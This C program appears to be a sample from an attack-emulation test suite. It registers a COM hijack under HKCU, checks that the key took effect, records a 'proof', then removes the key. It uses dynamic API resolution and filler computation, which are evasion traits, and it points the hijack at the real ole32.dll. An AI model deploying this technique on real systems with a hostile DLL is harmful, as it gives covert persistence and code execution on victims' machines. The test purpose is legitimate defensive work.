// SAMPLE: g2_08 | COM Object Hijacking via HKCU Registry | Group: Execution Hijacking
//
// Structurally normalized implementation — preserves original runtime behavior.
//
// Compile: x86_64-w64-mingw32-gcc -O2 -o g2_08_com_hijack.exe g2_08_com_hijack.c -lole32 -ladvapi32

#include "../shared/c1_proof.h"
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/* ── Dynamic API resolution infrastructure ── */

typedef LONG (WINAPI *fn_RegCreateKeyExA)(HKEY, LPCSTR, DWORD, LPSTR, DWORD,
    REGSAM, LPSECURITY_ATTRIBUTES, PHKEY, LPDWORD);
typedef LONG (WINAPI *fn_RegSetValueExA)(HKEY, LPCSTR, DWORD, DWORD,
    const BYTE*, DWORD);
typedef LONG (WINAPI *fn_RegOpenKeyExA)(HKEY, LPCSTR, DWORD, REGSAM, PHKEY);
typedef LONG (WINAPI *fn_RegQueryValueExA)(HKEY, LPCSTR, LPDWORD, LPDWORD,
    LPBYTE, LPDWORD);
typedef LONG (WINAPI *fn_RegCloseKey)(HKEY);
typedef LONG (WINAPI *fn_RegDeleteKeyA)(HKEY, LPCSTR);
typedef LONG (WINAPI *fn_RegDeleteTreeA)(HKEY, LPCSTR);
typedef BOOL  (WINAPI *fn_GetSystemDirectoryA)(LPSTR, UINT);
typedef HMODULE (WINAPI *fn_GetModuleHandleA)(LPCSTR);
typedef FARPROC (WINAPI *fn_GetProcAddress)(HMODULE, LPCSTR);
typedef int   (WINAPI *fn_stricmp)(const char*, const char*);

struct api_table {
    fn_RegCreateKeyExA  RegCreateKeyExA;
    fn_RegSetValueExA   RegSetValueExA;
    fn_RegOpenKeyExA    RegOpenKeyExA;
    fn_RegQueryValueExA RegQueryValueExA;
    fn_RegCloseKey      RegCloseKey;
    fn_RegDeleteKeyA    RegDeleteKeyA;
    fn_RegDeleteTreeA   RegDeleteTreeA;
    fn_GetSystemDirectoryA GetSystemDirectoryA;
    fn_GetModuleHandleA GetModuleHandleA;
    fn_GetProcAddress   GetProcAddress;
    fn_stricmp          stricmp_fn;
};

static int resolve_apis(struct api_table *api) {
    HMODULE hAdvapi = LoadLibraryA("advapi32.dll");
    HMODULE hKernel = LoadLibraryA("kernel32.dll");
    HMODULE hMsvcrt = LoadLibraryA("msvcrt.dll");
    if (!hAdvapi || !hKernel || !hMsvcrt) return -1;

    fn_GetProcAddress gp = (fn_GetProcAddress)(void*)GetProcAddress;

    api->RegCreateKeyExA  = (fn_RegCreateKeyExA)(void*)gp(hAdvapi, "RegCreateKeyExA");
    api->RegSetValueExA   = (fn_RegSetValueExA)(void*)gp(hAdvapi, "RegSetValueExA");
    api->RegOpenKeyExA    = (fn_RegOpenKeyExA)(void*)gp(hAdvapi, "RegOpenKeyExA");
    api->RegQueryValueExA = (fn_RegQueryValueExA)(void*)gp(hAdvapi, "RegQueryValueExA");
    api->RegCloseKey      = (fn_RegCloseKey)(void*)gp(hAdvapi, "RegCloseKey");
    api->RegDeleteKeyA    = (fn_RegDeleteKeyA)(void*)gp(hAdvapi, "RegDeleteKeyA");
    api->RegDeleteTreeA   = (fn_RegDeleteTreeA)(void*)gp(hAdvapi, "RegDeleteTreeA");
    api->GetSystemDirectoryA = (fn_GetSystemDirectoryA)(void*)gp(hKernel, "GetSystemDirectoryA");
    api->GetModuleHandleA = (fn_GetModuleHandleA)(void*)gp(hKernel, "GetModuleHandleA");
    api->GetProcAddress   = gp;
    api->stricmp_fn       = (fn_stricmp)(void*)gp(hMsvcrt, "_stricmp");

    if (!api->RegCreateKeyExA || !api->RegSetValueExA || !api->RegOpenKeyExA ||
        !api->RegQueryValueExA || !api->RegCloseKey || !api->RegDeleteKeyA ||
        !api->GetSystemDirectoryA || !api->stricmp_fn)
        return -1;

    return 0;
}

/* ── Auxiliary workload: CRC32 checksum computation ── */

static uint32_t aux_crc32_compute(const char *data, size_t len) {
    uint32_t table[256];
    for (uint32_t i = 0; i < 256; i++) {
        uint32_t c = i;
        for (int j = 0; j < 8; j++)
            c = (c & 1) ? (0xEDB88320u ^ (c >> 1)) : (c >> 1);
        table[i] = c;
    }
    uint32_t crc = 0xFFFFFFFFu;
    for (size_t i = 0; i < len; i++)
        crc = table[(crc ^ (unsigned char)data[i]) & 0xFF] ^ (crc >> 8);
    return crc ^ 0xFFFFFFFFu;
}

/* ── Auxiliary workload: small matrix computation ── */

static void aux_matrix_multiply(const int *A, const int *B, int *C, int n) {
    for (int i = 0; i < n; i++) {
        for (int j = 0; j < n; j++) {
            int sum = 0;
            for (int k = 0; k < n; k++)
                sum += A[i * n + k] * B[k * n + j];
            C[i * n + j] = sum;
        }
    }
}

static void run_auxiliary_workload(void) {
    int mat_a[4][4] = {{1,2,3,4},{5,6,7,8},{9,10,11,12},{13,14,15,16}};
    int mat_b[4][4] = {{2,0,1,0},{0,2,0,1},{1,0,2,0},{0,1,0,2}};
    int mat_c[4][4];
    aux_matrix_multiply((int*)mat_a, (int*)mat_b, (int*)mat_c, 4);

    char buf[64];
    int len = snprintf(buf, sizeof(buf), "%d%d%d%d",
                       mat_c[0][0], mat_c[1][1], mat_c[2][2], mat_c[3][3]);
    volatile uint32_t chk = aux_crc32_compute(buf, (size_t)len);
    (void)chk;
}

/* ── Registry cleanup helper ── */

static LONG reg_delete_tree_resolved(struct api_table *api, HKEY hRoot, const char *subkey) {
    if (api->RegDeleteTreeA)
        return api->RegDeleteTreeA(hRoot, subkey);

    char child[512];
    snprintf(child, sizeof(child), "%s\\InprocServer32", subkey);
    api->RegDeleteKeyA(hRoot, child);
    return api->RegDeleteKeyA(hRoot, subkey);
}

/* ── Constants ── */

#define TARGET_CLSID_STR "{47F52A4B-7670-4AEB-93AB-C2BEFF2C5A5E}"

#define HKCU_CLSID_PATH \
    "Software\\Classes\\CLSID\\" TARGET_CLSID_STR "\\InprocServer32"

#define HKCU_CLSID_ROOT \
    "Software\\Classes\\CLSID\\" TARGET_CLSID_STR

/* ── Main ── */

int main(void) {
    struct api_table api;
    char dllPath[MAX_PATH];
    HKEY hKey = NULL;
    LONG rc;

    /* Run auxiliary workload for binary layout normalization */
    run_auxiliary_workload();

    /* Resolve all Win32 APIs dynamically */
    if (resolve_apis(&api) != 0) {
        fprintf(stderr, "[com_hijack] API resolution failed\n");
        return EXIT_FAILURE;
    }

    /*
     * Step 1: Determine payload DLL path
     */
    if (!api.GetSystemDirectoryA(dllPath, MAX_PATH)) {
        fprintf(stderr, "[com_hijack] GetSystemDirectoryA failed: %lu\n",
                GetLastError());
        return EXIT_FAILURE;
    }
    strncat(dllPath, "\\ole32.dll", MAX_PATH - strlen(dllPath) - 1);

    printf("[com_hijack] Hijack payload path: %s\n", dllPath);
    printf("[com_hijack] Target CLSID: " TARGET_CLSID_STR "\n");

    /*
     * Step 2: Write HKCU CLSID registry key (the hijack)
     */
    rc = api.RegCreateKeyExA(
        HKEY_CURRENT_USER,
        HKCU_CLSID_PATH,
        0, NULL,
        REG_OPTION_NON_VOLATILE,
        KEY_SET_VALUE | KEY_READ,
        NULL,
        &hKey,
        NULL);
    if (rc != ERROR_SUCCESS) {
        fprintf(stderr, "[com_hijack] RegCreateKeyExA failed: %ld\n", rc);
        return EXIT_FAILURE;
    }

    /* Set default value = payload DLL path */
    rc = api.RegSetValueExA(hKey, NULL, 0, REG_SZ,
                            (const BYTE *)dllPath,
                            (DWORD)(strlen(dllPath) + 1));
    if (rc != ERROR_SUCCESS) {
        fprintf(stderr, "[com_hijack] RegSetValueExA failed: %ld\n", rc);
        api.RegCloseKey(hKey);
        reg_delete_tree_resolved(&api, HKEY_CURRENT_USER, HKCU_CLSID_ROOT);
        return EXIT_FAILURE;
    }

    /* ThreadingModel = "Apartment" */
    const char *tm = "Apartment";
    api.RegSetValueExA(hKey, "ThreadingModel", 0, REG_SZ,
                       (const BYTE *)tm, (DWORD)(strlen(tm) + 1));

    api.RegCloseKey(hKey);
    hKey = NULL;

    printf("[com_hijack] HKCU CLSID key written successfully.\n");

    /*
     * Step 3: Verify the key was written correctly
     */
    rc = api.RegOpenKeyExA(HKEY_CURRENT_USER, HKCU_CLSID_PATH,
                           0, KEY_READ, &hKey);
    if (rc != ERROR_SUCCESS) {
        fprintf(stderr, "[com_hijack] Verification: RegOpenKeyExA failed: %ld\n", rc);
        reg_delete_tree_resolved(&api, HKEY_CURRENT_USER, HKCU_CLSID_ROOT);
        return EXIT_FAILURE;
    }

    char readBack[MAX_PATH] = {0};
    DWORD cbData = MAX_PATH;
    DWORD dwType = 0;
    rc = api.RegQueryValueExA(hKey, NULL, NULL, &dwType,
                              (LPBYTE)readBack, &cbData);
    api.RegCloseKey(hKey);
    hKey = NULL;

    if (rc != ERROR_SUCCESS || dwType != REG_SZ) {
        fprintf(stderr, "[com_hijack] Verification: RegQueryValueExA failed: %ld\n", rc);
        reg_delete_tree_resolved(&api, HKEY_CURRENT_USER, HKCU_CLSID_ROOT);
        return EXIT_FAILURE;
    }

    if (api.stricmp_fn(readBack, dllPath) != 0) {
        fprintf(stderr, "[com_hijack] Verification mismatch: got '%s'\n", readBack);
        reg_delete_tree_resolved(&api, HKEY_CURRENT_USER, HKCU_CLSID_ROOT);
        return EXIT_FAILURE;
    }

    printf("[com_hijack] Registry verified: InprocServer32 = '%s'\n", readBack);
    printf("[com_hijack] COM hijack is ARMED — CoCreateInstance for " TARGET_CLSID_STR
           " will load attacker DLL.\n");

    /*
     * Step 4: Write C1 proof (COMHijackRegistered contract)
     */
    int proof_rc = write_c1_proof("g2_08_com_hijack", "COMHijackRegistered");
    if (proof_rc != 0) {
        fprintf(stderr, "[com_hijack] write_c1_proof failed: %d\n", proof_rc);
        reg_delete_tree_resolved(&api, HKEY_CURRENT_USER, HKCU_CLSID_ROOT);
        return EXIT_FAILURE;
    }

    printf("[com_hijack] C1 proof written — COMHijackRegistered verified.\n");

    /*
     * Step 5: Cleanup — remove the HKCU CLSID key
     */
    LONG del_rc = reg_delete_tree_resolved(&api, HKEY_CURRENT_USER, HKCU_CLSID_ROOT);
    if (del_rc != ERROR_SUCCESS) {
        fprintf(stderr, "[com_hijack] Warning: cleanup RegDeleteTree failed: %ld\n",
                del_rc);
    } else {
        printf("[com_hijack] HKCU CLSID key cleaned up.\n");
    }

    return EXIT_SUCCESS;
}
